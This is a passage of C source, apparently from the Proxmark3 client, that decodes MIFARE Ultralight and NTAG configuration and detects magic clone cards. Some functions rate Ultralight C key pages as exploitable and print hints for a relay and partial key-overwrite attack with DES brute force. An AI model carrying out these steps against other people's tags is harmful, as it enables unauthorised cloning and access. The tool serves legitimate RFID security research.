    PrintAndLogEx(INFO, "    aeskey  [49/0x31]: %s [%s]", sprint_hex(data + 4, 4), sprint_ascii(data + 4, 4));
    PrintAndLogEx(INFO, "    aeskey  [50/0x32]: %s [%s]", sprint_hex(data + 8, 4), sprint_ascii(data + 8, 4));
    PrintAndLogEx(INFO, "    aeskey  [51/0x33]: %s [%s]", sprint_hex(data + 12, 4), sprint_ascii(data + 12, 4));
    PrintAndLogEx(INFO, "aes key: " _GREEN_("%s"), sprint_hex_inrow(SwapEndian64(data, 16, 16), 16));
    return PM3_SUCCESS;
}

// Only takes 16 bytes of data.  Now key data available here
// UL-C key page write protection, from the config pages 0x28..0x2B
typedef enum {
    ULC_CFG_UNKNOWN = 0,
    ULC_CFG_LOCKED,     // lock byte 3 locks the key pages
    ULC_CFG_RELAY,      // key pages writable after authentication
    ULC_CFG_OPEN,       // key pages 0x2C..0x2E writable without authentication
    ULC_CFG_READ_PROTECTED,
} ulc_cfg_vuln_t;

static ulc_cfg_vuln_t ulc_config_vuln(const uint8_t *data) {
    // page 0x28 byte 1 (lock byte 3), bit 7 locks the key pages 0x2C..0x2F
    if (data[1] & 0x80) {
        return ULC_CFG_LOCKED;
    }
    // writes need authentication from page AUTH0 on
    if (data[8] >= 0x2F) {
        return ULC_CFG_OPEN;
    }
    return ULC_CFG_RELAY;
}

// eprint 2026/100 "BREAKMEIFYOUCAN!"
static void ulc_print_vuln_hint(ulc_cfg_vuln_t v) {
    switch (v) {
        case ULC_CFG_RELAY:
            PrintAndLogEx(HINT, "Hint: Key pages not locked. Relay a reader authentication, overwrite three key pages,");
            PrintAndLogEx(HINT, "      then recover the fourth with " _YELLOW_("`hf mfu desbrute --reader`") " ( eprint 2026/100 )");
            break;
        case ULC_CFG_OPEN:
            PrintAndLogEx(HINT, "Hint: Key pages writable without authentication. Overwrite three key pages,");
            PrintAndLogEx(HINT, "      then recover the fourth with " _YELLOW_("`hf mfu desbrute --reader`") " ( eprint 2026/100 )");
            break;
        case ULC_CFG_UNKNOWN:
        case ULC_CFG_LOCKED:
        case ULC_CFG_READ_PROTECTED:
        default:
            break;
    }
}

// green = exploitable, red = not
static void ulc_print_config_verdict(ulc_cfg_vuln_t v) {
    switch (v) {
        case ULC_CFG_LOCKED:
            PrintAndLogEx(SUCCESS, "ULC config... " _RED_("locked"));
            break;
        case ULC_CFG_RELAY:
            PrintAndLogEx(SUCCESS, "ULC config... " _GREEN_("relay"));
            PrintAndLogEx(SUCCESS, "Attack....... " _GREEN_("relayed auth 75%%"));
            break;
        case ULC_CFG_OPEN:
            PrintAndLogEx(SUCCESS, "ULC config... " _GREEN_("unlocked"));
            PrintAndLogEx(SUCCESS, "Attack....... " _GREEN_("partial key overwrite"));
            break;
        case ULC_CFG_READ_PROTECTED:
            PrintAndLogEx(INFO, "ULC config... " _YELLOW_("read protected"));
            break;
        case ULC_CFG_UNKNOWN:
        default:
            break;
    }
}

static ulc_cfg_vuln_t ulc_print_configuration(const uint8_t *data) {

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("UL-C Configuration") " --------------------------");
    PrintAndLogEx(INFO, "Total memory....... " _YELLOW_("%u") " bytes", MAX_ULC_BLOCKS * 4);
    PrintAndLogEx(INFO, "Available memory... " _YELLOW_("%u") " bytes", (MAX_ULC_BLOCKS - 4) * 4);
    PrintAndLogEx(INFO, "40 / 0x28 | %s - %s Higher lockbits", sprint_hex(data, 4), sprint_bin(data, 2));
    PrintAndLogEx(INFO, "41 / 0x29 | %s - %s Counter", sprint_hex(data + 4, 4), sprint_bin(data + 4, 2));

    bool validAuth = (data[8] >= 0x03 && data[8] < 0x30);
    if (validAuth) {
        PrintAndLogEx(INFO, "42 / 0x2A | %s Auth0 Page " _YELLOW_("%d") "/" _YELLOW_("0x%02X") " and above need authentication"
                      , sprint_hex(data + 8, 4)
                      , data[8]
                      , data[8]
                     );
    } else {
        if (data[8] == 0) {
            PrintAndLogEx(INFO, "42 / 0x2A | %s Auth0 default", sprint_hex(data + 8, 4));
        } else if (data[8] == 0x30) {
            PrintAndLogEx(INFO, "42 / 0x2A | %s Auth0 " _GREEN_("unlocked"), sprint_hex(data + 8, 4));
        } else {
            PrintAndLogEx(INFO, "42 / 0x2A | %s Auth0 " _RED_("byte is out-of-range"), sprint_hex(data + 8, 4));
        }
    }

    PrintAndLogEx(INFO, "43 / 0x2B | %s Auth1 %s",
                  sprint_hex(data + 12, 4),
                  (data[12] & 1) ? "write access restricted" : _RED_("R/W access restricted")
                 );

    return ulc_config_vuln(data);
}

static ulc_cfg_vuln_t mfu_print_dump_ulc_config(const mfu_dump_t *card, uint16_t block_cnt);

static int ulaes_print_configuration(uint8_t *data, uint8_t start_page) {

    // first call
    if (start_page == 0x29) {
        PrintAndLogEx(NORMAL, "");
        PrintAndLogEx(INFO, "--- " _CYAN_("UL-AES Configuration") " --------------------------");

        bool rid_act = (data[0] & 0x01);
        bool sec_msg_act = (data[0] & 0x02);
        bool prot = (data[4] & 0x80);
        bool cfglck = (data[4] & 0x40);
        bool cnt_inc_en = (data[4] & 0x08);
        bool cnt_rd_en = (data[4] & 0x04);
        uint16_t authlim = (data[6]) | ((data[7] & 0x3) << 8);

        PrintAndLogEx(INFO, " cfg0 [%u/0x%02X]     " _YELLOW_("%s"), start_page, start_page, sprint_hex_inrow(data, 4));

        PrintAndLogEx(INFO, "                    - Random ID is %s", (rid_act) ? _RED_("enabled") : _GREEN_("disabled"));
        PrintAndLogEx(INFO, "                    - Secure messaging is %s", (sec_msg_act) ? _RED_("enabled") : _RED_("disabled"));
        if (data[3] < 0x3c) {
            PrintAndLogEx(INFO, "                    - page " _YELLOW_("%d") " and above need authentication", data[3]);
        } else {
            PrintAndLogEx(INFO, "                    - pages don't need authentication");
        }
        start_page++;

        PrintAndLogEx(INFO, " cfg1 [%u/0x%02X]     " _YELLOW_("%s"), start_page, start_page,  sprint_hex_inrow(data + 4, 4));

        if (authlim == 0) {
            PrintAndLogEx(INFO, "                    - " _GREEN_("Unlimited authentication attempts"));
        } else {
            PrintAndLogEx(INFO, "                    - Max number of authentication attempts is " _YELLOW_("%d"), authlim);
        }
        PrintAndLogEx(INFO, "                    - %s access requires authentication", (prot) ? _RED_("Read and write") : "Write");
        PrintAndLogEx(INFO, "                    - User configuration is %s", (cfglck) ? _RED_("locked") : _GREEN_("unlocked"));
        PrintAndLogEx(INFO, "                    - Counter 2 increment access %s authentication", (cnt_inc_en) ? _GREEN_("does not require") : _RED_("requires"));
        PrintAndLogEx(INFO, "                    - Counter 2      read access %s authentication", (cnt_rd_en) ? _GREEN_("does not require") : _RED_("requires"));
        start_page++;

        PrintAndLogEx(INFO, " RFU [%u/0x%02X]      " _YELLOW_("%s"), start_page, start_page,  sprint_hex_inrow(data + 8, 4));
        start_page++;

        PrintAndLogEx(INFO, " RFU [%u/0x%02X]      " _YELLOW_("%s"), start_page, start_page,  sprint_hex_inrow(data + 12, 4));
    } else if (start_page == 0x2D) {

        bool lck_aes1 = (data[0] & 0x80);
        bool lck_aes0 = (data[0] & 0x40);
        bool block_lck = (data[0] & 0x20);
        PrintAndLogEx(INFO, " CMAC cfg [%u/0x%02X] " _YELLOW_("%s"), start_page, start_page,  sprint_hex_inrow(data, 4));
        PrintAndLogEx(INFO, "                    -  AESKey 1 is %s", (lck_aes1) ? _RED_("locked") : _GREEN_("unlocked"));
        PrintAndLogEx(INFO, "                    -  AESKey 0 is %s", (lck_aes0) ? _RED_("locked") : _GREEN_("unlocked"));
        PrintAndLogEx(INFO, "                    -  Block lock key cfg is %s", (block_lck) ? _RED_("perma locked") : _GREEN_("unlocked"));
    }
    return PM3_SUCCESS;
}

// bit 0 is the UID, bit 1 the NFC counter and bit 2 the tamper message. 8 and 9 are for NTAG 22x DNA, 0 is off
static uint8_t ntag_get_ascii_mirror(uint64_t tagtype, const uint8_t *cfg) {

    if (tagtype & MFU_TT_NTAG_213_TT) {
        return cfg[0] >> 5;
    }

    // only the UID, the page switches it on
    if (tagtype & (MFU_TT_NTAG_210 | MFU_TT_NTAG_212)) {
        return (cfg[2] > 3) ? 1 : 0;
    }

    // all or nothing, only the SD types have a tamper status
    if (tagtype & (MFU_NTAG_223 | MFU_NTAG_224)) {
        if ((cfg[0] & 0x80) == 0) {
            return 0;
        }
        return (tagtype & (MFU_TT_NTAG_223_DNA_SD | MFU_TT_NTAG_224_DNA_SD)) ? 9 : 8;
    }
    return cfg[0] >> 6;
}

// UID, NFC counter and so on as text in the user memory, with an "x" between them
static void ntag_print_ascii_mirror(uint64_t tagtype, const uint8_t *cfg, uint8_t cfg_page) {

    if ((tagtype & MFU_NTAG_ASCII_MIRROR) == 0) {
        return;
    }

    static const struct {
        const char *desc;
        uint8_t len;
    } mirrors[] = {
        {"no ASCII mirror", 0},
        {"UID ASCII mirror", 14},
        {"NFC counter ASCII mirror", 6},
        {"UID and NFC counter ASCII mirror", 21},
        {"tag tamper ASCII mirror", 8},
        {"UID and tag tamper ASCII mirror", 23},
        {"NFC counter and tag tamper ASCII mirror", 15},
        {"UID, NFC counter, and tag tamper ASCII mirror", 30},
        {"UID, NFC counter, and SUNCMAC ASCII mirror", 38},
        {"UID, NFC counter, tag tamper, and SUNCMAC ASCII mirror", 49},
    };

    uint8_t mirror_conf = ntag_get_ascii_mirror(tagtype, cfg);
    uint8_t mirror_byte = (cfg[0] >> 4) & 0x03;
    uint8_t mirror_page = cfg[2];

    if (tagtype & MFU_TT_NTAG_213_TT) {
        //NTAG213TT has different ASCII mirroring options and config bytes interpretation from other ulev1 class tags
        mirror_byte = (cfg[0] >> 3) & 0x03;
    }

    PrintAndLogEx(INFO, "                    - %s", mirrors[mirror_conf].desc);

    if (mirror_conf) {
        // the tag leaves out the NFC counter if it is disabled
        uint8_t shown = mirror_conf;
        if ((mirror_conf < 8) && ((cfg[4] & 0x10) == 0)) {
            shown &= ~0x02;
        }

        // valid mirror start page and byte position within start page.
        // The dynamic lock bytes are between user memory and configuration, NTAG210 has none
        const int user_end = (tagtype & MFU_TT_NTAG_210) ? cfg_page : cfg_page - 1;
        const char *status = _GREEN_("ok");
        if (shown == 0) {
            status = _YELLOW_("NFC counter disabled");
        } else if ((mirror_page < 4) || ((mirror_page * 4) + mirror_byte + mirrors[shown].len > user_end * 4)) {
            status = _YELLOW_("Invalid value");
        }
        PrintAndLogEx(INFO, "                    - mirror start page %02X | byte pos %02X - %s", mirror_page, mirror_byte, status);
    }
}

static int ulev1_print_configuration(uint64_t tagtype, uint8_t *data, uint8_t startPage) {

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("Tag Configuration"));

    bool strg_mod_en = (data[0] & 0x04);
    uint8_t authlim = (data[4] & 0x07);
    bool nfc_cnf_prot_pwd = ((data[4] & 0x08) == 0x08);
    bool nfc_cnf_en  = ((data[4] & 0x10) == 0x10);
    bool cfglck = ((data[4] & 0x40) == 0x40);
    bool prot = ((data[4] & 0x80) == 0x80);

    uint8_t vctid = data[5];

    PrintAndLogEx(INFO, "  cfg0 [%u/0x%02X]: " _YELLOW_("%s"), startPage, startPage, sprint_hex_inrow(data, 4));

    ntag_print_ascii_mirror(tagtype, data, startPage);

    if (tagtype & (MFU_TT_NTAG_213_F | MFU_TT_NTAG_216_F)) {
        bool sleep_en = (data[0] & 0x08);
        strg_mod_en = (data[0] & 0x04);
        uint8_t fdp_conf = (data[0] & 0x03);

        PrintAndLogEx(INFO, "                    - SLEEP mode %s", (sleep_en) ? "enabled" : "disabled");

        switch (fdp_conf) {
            case 0:
                PrintAndLogEx(INFO, "                    - no field detect");
                break;
            case 1:
                PrintAndLogEx(INFO, "                    - enabled by first State-of-Frame ( start of communication )");
                break;
            case 2:
                PrintAndLogEx(INFO, "                    - enabled by selection of the tag");
                break;
            case 3:
                PrintAndLogEx(INFO, "                    - enabled by field presence");
                break;
            default:
                break;
        }
    }
    PrintAndLogEx(INFO, "                    - strong modulation mode %s", (strg_mod_en) ? "enabled" : "disabled");

    if (data[3] < 0xff)
        PrintAndLogEx(INFO, "                    - page %d and above need authentication", data[3]);
    else
        PrintAndLogEx(INFO, "                    - pages don't need authentication");

    uint8_t tt_enabled = 0;
    uint8_t tt_message[4] = {0x00};
    uint8_t tt_msg_resp_len = 0;
    uint8_t tt_status_resp[5] = {0x00};

    if (tagtype & MFU_TT_NTAG_213_TT) {
        tt_enabled = (data[1] & 0x02);
        tt_msg_resp_len = ul_read(45, tt_message, 4, false);

        PrintAndLogEx(INFO, "                    - tamper detection feature is %s"
                      , (tt_enabled) ? _GREEN_("ENABLED") : "disabled"
                     );

        switch (data[1] & 0x06) {
            case 0x00:
                PrintAndLogEx(INFO, "                    - tamper message is unlocked and read/write enabled");
                break;
            case 0x02:
                PrintAndLogEx(INFO, "                    - tamper message is reversibly read/write locked in memory while the tamper feature is enabled");
                break;
            case 0x04:
            case 0x06:
                PrintAndLogEx(INFO, "                    - tamper message is permanently read/write locked in memory");
                break;
            default:
                break;
        }
    }

    PrintAndLogEx(INFO, "  cfg1 [%u/0x%02X]: " _YELLOW_("%s"), startPage + 1, startPage + 1,  sprint_hex_inrow(data + 4, 4));
    if (authlim == 0)
        PrintAndLogEx(INFO, "                    - " _GREEN_("Unlimited password attempts"));
    else
        PrintAndLogEx(INFO, "                    - Max number of password attempts is " _YELLOW_("%d"), authlim);

    PrintAndLogEx(INFO, "                    - NFC counter %s", (nfc_cnf_en) ? "enabled" : "disabled");
    PrintAndLogEx(INFO, "                    - NFC counter %s", (nfc_cnf_prot_pwd) ? "password protection enabled" : "not protected");

    PrintAndLogEx(INFO, "                    - user configuration %s", cfglck ? "permanently locked" : "writeable");
    PrintAndLogEx(INFO, "                    - %s access is protected with password", prot ? "read and write" : "write");
    PrintAndLogEx(INFO, "                    - %02X, Virtual Card Type Identifier is %sdefault", vctid, (vctid == 0x05) ? "" : "not ");
    PrintAndLogEx(INFO, "  PWD  [%u/0x%02X]: %s ( cannot be read )", startPage + 2, startPage + 2,  sprint_hex_inrow(data + 8, 4));
    PrintAndLogEx(INFO, "  PACK [%u/0x%02X]: %s     ( cannot be read )", startPage + 3, startPage + 3,  sprint_hex_inrow(data + 12, 2));
    PrintAndLogEx(INFO, "  RFU  [%u/0x%02X]:     %s ( cannot be read )", startPage + 3, startPage + 3,  sprint_hex_inrow(data + 14, 2));

    if (tagtype & MFU_TT_NTAG_213_TT) {
        if (data[1] & 0x06) {
            PrintAndLogEx(INFO, "TT_MSG [45/0x2D]: %s ( cannot be read )", sprint_hex_inrow(tt_message, tt_msg_resp_len));
            PrintAndLogEx(INFO, "                    - tamper message is masked in memory");
        } else {
            PrintAndLogEx(INFO, "TT_MSG [45/0x2D]: %s", sprint_hex_inrow(tt_message, tt_msg_resp_len));
            PrintAndLogEx(INFO, "                    - tamper message is %s and is readable/writablbe in memory", sprint_hex(tt_message, tt_msg_resp_len));
        }
    }

    //The NTAG213TT only returns meaningful information for the fields below if the tamper feature is enabled
    if ((tagtype & MFU_TT_NTAG_213_TT) && tt_enabled) {

        int tt_status_len = ntagtt_getTamperStatus(tt_status_resp, 5);
        if (tt_status_len != 5) {
            PrintAndLogEx(WARNING, "Error sending the READ_TT_STATUS command to tag\n");
            return PM3_ESOFT;
        }

        PrintAndLogEx(NORMAL, "");
        PrintAndLogEx(INFO, "--- " _CYAN_("Tamper Status"));
        PrintAndLogEx(INFO, "  READ_TT_STATUS: %s", sprint_hex_inrow(tt_status_resp, 5));

        PrintAndLogEx(INFO, "     Tamper status result from this power-up:");
        switch (tt_status_resp[4]) {
            case 0x43:
                PrintAndLogEx(INFO, "            - Tamper loop was detcted as closed during this power-up");
                break;
            case 0x4F:
                PrintAndLogEx(INFO, "            - Tamper loop was detected as open during this power-up");
                break;
            case 0x49:
                PrintAndLogEx(INFO, "            - Tamper loop measurement was not enabled or not valid during this power-up");
                break;
            default:
                break;
        }

        PrintAndLogEx(INFO, "     Tamper detection permanent memory:");
        if ((tt_status_resp[0] | tt_status_resp [1] | tt_status_resp[2] | tt_status_resp[3]) == 0x00)

            PrintAndLogEx(INFO, "            - Tamper loop has never been detected as open during power-up");
        else {
            PrintAndLogEx(INFO, "            - Tamper loop was detected as open during power-up at least once");
            PrintAndLogEx(INFO, "            - Tamper message returned by READ_TT_STATUS command: %s", sprint_hex(tt_status_resp, 4));
        }
    }
    return PM3_SUCCESS;
}

// First configuration page, it holds AUTH0. 0 if there is none or the layout is unknown
static uint8_t mfu_get_config_page(uint64_t tagtype, const uint8_t *version) {

    if (tagtype & MFU_NTAG_I2C_PLUS) {
        return MFU_NTAG_I2C_PLUS_CFG_PAGE;
    }

    if (tagtype & MFU_NTAG_223) {
        return MFU_NTAG_223_CFG_PAGE;
    }

    if (tagtype & MFU_NTAG_224) {
        return MFU_NTAG_224_CFG_PAGE;
    }

    // NTAG 210u and the first NTAG I2C have no password, none is known for the Nano
    if (tagtype & (MFU_TT_UL_NANO_40 | MFU_TT_NTAG_210u | MFU_TT_NTAG_I2C_1K | MFU_TT_NTAG_I2C_2K)) {
        return 0;
    }

    // unlisted EV1 variant or clone, go by the storage size it reports
    if (tagtype & MFU_TT_UL_EV1) {
        if (version[6] == 0x0B) {
            return MAX_ULEV1a_BLOCKS - 3;
        }
        return (version[6] == 0x0E) ? MAX_ULEV1b_BLOCKS - 3 : 0;
    }

    // the last four pages
    for (size_t i = 1; i < ARRAYLEN(UL_TYPES_ARRAY); i++) {
        if ((tagtype & UL_TYPES_ARRAY[i]) == UL_TYPES_ARRAY[i]) {
            return UL_MEMORY_ARRAY[i] - 3;
        }
    }
    return 0;
}

// NTAG I2C and NTAG 22x DNA have registers, keys or a counter limit after their configuration.
// Page with their dynamic lock bytes, the user memory ends before it. 0 for all other tags
static uint8_t mfu_get_lock_page(const uint8_t *version) {

    // NTAG, from any vendor
    if (version[2] != 0x04) {
        return 0;
    }

    // all NTAG I2C
    if (version[3] == 0x05) {
        return MFU_NTAG_I2C_PLUS_CFG_PAGE - 1;
    }

    if (version[4] == 0x04) {
        return MFU_NTAG_223_CFG_PAGE - 1;
    }
    return (version[4] == 0x05) ? MFU_NTAG_224_CFG_PAGE - 1 : 0;
}

// First page after the user memory, by the version bytes of a tag or a dump. 0 if it isn't known
static uint8_t mfu_get_user_end(const uint8_t *version, uint16_t pages) {

    uint8_t lock_page = mfu_get_lock_page(version);
    if (lock_page) {
        return lock_page;
    }

    // no version bytes, go by the number of pages. The key pages are missing in an UL-C dump without key
    if (version[6] == 0x00) {
        switch (pages) {
            case MAX_UL_BLOCKS + 1:
                return 0x10;
            // unknown tag, it has page 0x2C but not 0x30
            case 0:
            case MAX_NTAG_203 + 1:
            case MAX_NTAG_213 + 1:
            case MAX_ULC_BLOCKS + 1:
            case MFU_ULC_KEY0_PAGE:
                return 0x28;
            case MAX_ST25TN01K + 1:
                return 0x2C;
            case MAX_MY_D_MOVE + 1:
                return 0x24;
            default:
                return 0;
        }
    }

    // storage size. There are bigger EV1 types, but their layout isn't known
    const bool is_ul = (version[2] == 0x03);
    switch (version[6]) {
        case 0x0B:
            return 0x10;
        case 0x0E:
            return 0x24;
        case 0x0F:
            return 0x28;
        case 0x11:
            return (is_ul || version[5]) ? 0 : 0x82;
        case 0x13:
            return (is_ul || version[4] == 0) ? 0 : 0xE2;
        default:
            return 0;
    }
}

// number of pages of an unlisted tag or clone, 0 if unknown
static uint8_t mfu_get_unlisted_pages(const uint8_t *version) {

    switch (mfu_get_lock_page(version)) {
        case MFU_NTAG_I2C_PLUS_CFG_PAGE - 1:
            return MAX_NTAG_I2C_1K + 1;
        case MFU_NTAG_223_CFG_PAGE - 1:
            return MAX_NTAG_223_DNA + 1;
        case MFU_NTAG_224_CFG_PAGE - 1:
            return MAX_NTAG_224_DNA + 1;
        default:
            break;
    }

    // same storage size as a NTAG 213
    if (version[2] == 0x03 && version[4] == 0x04) {
        return MAX_UL_AES + 1;
    }

    // storage size
    switch (version[6]) {
        case 0x0B:
            return MAX_ULEV1a_BLOCKS + 1;
        case 0x0E:
            return MAX_ULEV1b_BLOCKS + 1;
        case 0x0F:
            return MAX_NTAG_213 + 1;
        case 0x11:
            return MAX_NTAG_215 + 1;
        case 0x13:
            return MAX_NTAG_216 + 1;
        default:
            return 0;
    }
}

// Testing known passwords is only safe without a limit, past it the memory stays locked for good.
// A clone can report one chip and have the layout of another, so check every place a limit can be in
static bool mfu_pwd_test_ok(uint64_t tagtype, const uint8_t *conf) {

    // NTAG 224 DNA has an AES key, no password
    if ((conf[4] & 0x07) || (tagtype & MFU_NTAG_224)) {
        return false;
    }

    if (tagtype & (MFU_NTAG_I2C_PLUS | MFU_NTAG_223 | MFU_TT_UL_EV1)) {

        // AUTH_LIM of NTAG 22x
        if (conf[6] || (conf[7] & 0x03)) {
            return false;
        }

        // PWD and PACK read as zeros, blank user memory is all zeros
        static const uint8_t zeros[8] = {0};
        if (memcmp(conf + 8, zeros, 6) != 0 || memcmp(conf, zeros, 8) == 0) {
            PrintAndLogEx(DEBUG, "Not a plausible configuration, known passwords not tested");
            return false;
        }
    }
    return true;
}

// NTAG I2C plus and NTAG 22x DNA. AUTH0, PROT, PWD and PACK as on NTAG 21x, the other fields differ
static void ntag_print_configuration(uint64_t tagtype, const uint8_t *data, uint8_t page) {

    const bool is_i2c = (tagtype & MFU_NTAG_I2C_PLUS);
    const bool is_aes = (tagtype & MFU_NTAG_224);
    const char *auth = (is_aes) ? "authentication" : "password";

    // AUTH0 outside first..last turns the protection off. NTAG I2C plus has its limit as a power of two
    uint8_t auth0 = data[3];
    uint8_t first = (is_aes) ? 3 : 0;
    uint8_t last = MFU_NTAG_I2C_PLUS_PROT_LAST;
    uint16_t authlim = (data[4] & 0x07) ? 1 << (data[4] & 0x07) : 0;
    if (is_i2c == false) {
        auth0 &= 0x7F;
        last = (is_aes) ? MAX_NTAG_224_DNA : MAX_NTAG_223_DNA;
        authlim = ((data[7] & 0x03) << 8) | data[6];
    }

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("Tag Configuration"));
    PrintAndLogEx(INFO, "  cfg0 [%u/0x%02X]: " _YELLOW_("%s"), page, page, sprint_hex_inrow(data, 4));
    ntag_print_ascii_mirror(tagtype, data, page);
    if (auth0 >= first && auth0 <= last) {
        PrintAndLogEx(INFO, "                    - page %u and above need authentication", auth0);
    } else {
        PrintAndLogEx(INFO, "                    - pages don't need authentication");
    }

    PrintAndLogEx(INFO, "  cfg1 [%u/0x%02X]: " _YELLOW_("%s"), page + 1, page + 1, sprint_hex_inrow(data + 4, 4));
    if (authlim == 0) {
        PrintAndLogEx(INFO, "                    - " _GREEN_("Unlimited %s attempts"), auth);
    } else {
        PrintAndLogEx(INFO, "                    - Max number of %s attempts is " _YELLOW_("%u"), auth, authlim);
    }

    if (is_i2c == false) {
        PrintAndLogEx(INFO, "                    - NFC counter %s", (data[4] & 0x10) ? "enabled" : "disabled");
        PrintAndLogEx(INFO, "                    - user configuration %s", (data[4] & 0x40) ? "permanently locked" : "writeable");
    }
    PrintAndLogEx(INFO, "                    - %s access is protected with %s", (data[4] & 0x80) ? "read and write" : "write", auth);

    if (is_aes == false) {
        PrintAndLogEx(INFO, "  PWD  [%u/0x%02X]: %s ( cannot be read )", page + 2, page + 2, sprint_hex_inrow(data + 8, 4));
        PrintAndLogEx(INFO, "  PACK [%u/0x%02X]: %s     ( cannot be read )", page + 3, page + 3, sprint_hex_inrow(data + 12, 2));
    }
}

static int ulev1_print_counters(uint64_t tagtype, bool use_schann) {
    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("Tag Counters"));
    uint8_t tear[1] = {0};
    uint8_t counter[3] = {0, 0, 0};
    int len = 0;
    for (uint8_t i = 0; i < 3; ++i) {
        len = ulev1_readCounter(i, counter, sizeof(counter), use_schann);
        if (len == 3) {
            PrintAndLogEx(INFO, "       [%0d]: %s", i, sprint_hex(counter, 3));
            if ((tagtype & MFU_TT_UL_AES) != MFU_TT_UL_AES) {
                ulev1_readTearing(i, tear, sizeof(tear));
                PrintAndLogEx(SUCCESS, "            - %02X tearing ( %s )"
                              , tear[0]
                              , (tear[0] == 0xBD) ? _GREEN_("ok") : _RED_("fail")
                             );
            }
        }
    }
    return len;
}

static int ulev1_print_signature(uint64_t tagtype, uint8_t *uid, uint8_t *signature, size_t signature_len) {
    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("Tag Signature"));
    int index = -1;
    if (signature_len == 32) {
        index = originality_check_verify(uid, 7, signature, signature_len, PK_MFUL);
    } else if (signature_len == 48) {
        index = originality_check_verify(uid, 7, signature, signature_len, PK_MFULAES);
    }
    return originality_check_print(signature, signature_len, index);
}

static int ulev1_print_version(uint8_t *data) {
    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("Tag Version"));
    PrintAndLogEx(INFO, "       Raw bytes: " _YELLOW_("%s"), sprint_hex_inrow(data, 8));

    // only what the tag claims, clones can send the same bytes
    const ul_family_t *product = find_ul_family(data);
    if (product) {
        PrintAndLogEx(INFO, "     Reported as: %s ( %s )", product->name, product->model);
    }

    PrintAndLogEx(INFO, "       Vendor ID: %02X, %s", data[1], getTagInfo(data[1]));
    PrintAndLogEx(INFO, "    Product type: %s", getProductTypeStr(data[2]));
    PrintAndLogEx(INFO, " Product subtype: %02X, %s", data[3], (data[3] == 1) ? "17 pF" : "50pF");
    PrintAndLogEx(INFO, "   Major version: %02X", data[4]);
    PrintAndLogEx(INFO, "   Minor version: %02X", data[5]);
    PrintAndLogEx(INFO, "            Size: %s", getUlev1CardSizeStr(data[6]));
    PrintAndLogEx(INFO, "   Protocol type: %02X%s", data[7], (data[7] == 0x3) ? ", ISO14443-3 Compliant" : "");

    if (memcmp(data, "\x00\x04\x03\x03\x04\x00\x0F\x03", 8) == 0) {
        PrintAndLogEx(INFO, _RED_("Send copy to iceman of this command output!"));
    }

    return PM3_SUCCESS;
}

static int ntag_print_counter(void) {
    // NTAG has one counter. At address 0x02. With no tearing.
    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("Tag Counter"));
    uint8_t counter[3] = {0, 0, 0};
    uint16_t len;
    len = ulev1_readCounter(0x02, counter, sizeof(counter), false);
    PrintAndLogEx(INFO, "       [02]: %s", sprint_hex(counter, 3));
    return len;
}

/*
static int ulc_magic_test(){
    // Magic Ultralight test
        // Magic UL-C, by observation,
    // 1) it seems to have a static nonce response to 0x1A command.
    // 2) the deskey bytes is not-zero:d out on as datasheet states.
    // 3) UID - changeable, not only, but pages 0-1-2-3.
    // 4) use the ul_magic_test !  magic tags answers specially!
    int returnValue = UL_ERROR;
    iso14a_card_select_t card;
    uint8_t nonce1[11] = {0x00};
    uint8_t nonce2[11] = {0x00};
    if ( !ul_select(&card) ){
        return MFU_TT_UL_ERROR;
    }
    int status = ulc_requestAuthentication(nonce1, sizeof(nonce1));
    if ( status <= 0 ) {
        status = ulc_requestAuthentication(nonce2, sizeof(nonce2));
        returnValue =  ( !memcmp(nonce1, nonce2, 11) ) ? MFU_TT_UL_C_MAGIC : MFU_TT_UL_C;
    } else {
        returnValue = MFU_TT_UL;
    }
    DropField();
    return returnValue;
}
*/
static uint64_t ul_magic_test(void) {
    // Magic Ultralight tests
    // 1) take present UID, and try to write it back. OBSOLETE
    // 2) make a wrong length write to page0, and see if tag answers with ACK/NACK:

    DropField();

    iso14a_card_select_t card;
    if (ul_select_rats(&card) == false) {
        return MFU_TT_UL_ERROR;
    }

    /*
    // iceman:  how to proper identify RU based UID cards
    if (
        (memcmp(card.uid, "\xAA\x55\x39", 3) == 0) ||
        (memcmp(card.uid, "\xAA\x55\xC3", 3) == 0)
        ) {
            // Ul-5 MFU Ev1 FUID,
        return MFU_TT_UL_EV1_MAGIC;
    }
    */
    PrintAndLogEx(DEBUG, "%u - %s", card.ats_len, sprint_hex_inrow(card.ats, card.ats_len));

    // USCUID-UL cards
    if (card.ats_len == 18) {

        // USCUID-UL configuration
        // https://github.com/RfidResearchGroup/proxmark3/blob/master/doc/magic_cards_notes.md#uscuid-ul-configuration-guide
        // identify:   ATS len 18,
        //     First 8 bytes can vary depending on setup. next 8 bytes is GET VERSION data and finally 2 byte crc
        //
        //  \x85\x00\x00\xA0\x0A\x00\x0A\xC3 \x00\x04\x03\x01\x01\x00\x0B\x03 \xZZ\xZZ
        //
        // 7AFF - back door enabled
        // 8500 -
        //  if we ignore first 8 bytes we can identify regardless how card is configured
        //
        if (compare_ul_family(card.ats + 8, 8)) {
            return MFU_TT_MAGIC_4 | MFU_TT_MAGIC;
        }
    }

    // Direct write alternative cards
    if (card.ats_len == 14) {

        // UL Direct Write ,  UL-C Direct write,  NTAG 213 Direct write
        if (memcmp(card.ats, "\x0A\x78\x00\x81\x02\xDB\xA0\xC1\x19\x40\x2A\xB5", 12) == 0) {
            return MFU_TT_MAGIC_2;
        }
    }


    int status = ul_comp_write(0, NULL, 0, false);
    DropField();
    if (status == PM3_SUCCESS) {
        PrintAndLogEx(INFO, "comp write pass");
        return MFU_TT_MAGIC_2 | MFU_TT_MAGIC;
    }

    // check for GEN1A, GEN1B and NTAG21x
    PacketResponseNG resp;
    clearCommandBuffer();
    mf_chinese_ident_t payload = {
        .is_mfc = false,
        .keytype = MF_KEY_A,
    };
    SendCommandNG(CMD_HF_MIFARE_CIDENT, (uint8_t *)&payload, sizeof(payload));

    uint16_t is_generation = MAGIC_FLAG_NONE;
    if (WaitForResponseTimeout(CMD_HF_MIFARE_CIDENT, &resp, 1500)) {
        if ((resp.status == PM3_SUCCESS) && resp.length == sizeof(uint16_t)) {
